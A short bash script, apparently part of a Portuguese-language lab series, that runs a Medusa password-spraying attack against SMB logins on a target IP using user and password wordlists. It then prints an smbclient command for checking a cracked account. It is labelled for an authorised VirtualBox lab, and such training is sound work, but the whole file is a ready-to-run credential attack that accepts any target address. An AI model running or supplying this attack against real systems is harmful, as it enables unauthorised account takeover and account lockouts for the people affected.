#!/usr/bin/env bash
# 05 - Password spraying em SMB com Medusa
# Uso: ./05_password_spraying_smb.sh [IP_DO_ALVO]
# Laboratório controlado e autorizado (VirtualBox host-only) — uso educacional.

set -euo pipefail
TARGET="${1:-192.168.56.101}"
USERS="$(dirname "$0")/../wordlists/usuarios_smb.txt"
PASS="$(dirname "$0")/../wordlists/senhas_smb.txt"

echo "[*] Medusa -> SMB (smbnt) em $TARGET"
echo "    -t 2 (threads por host, lento p/ não travar contas) | -T 50 (hosts em paralelo)"
medusa -h "$TARGET" -U "$USERS" -P "$PASS" -M smbnt -t 2 -T 50

echo
echo "[*] Validar o acesso encontrado:"
echo "    smbclient -L //$TARGET/ -U <usuario_encontrado>"
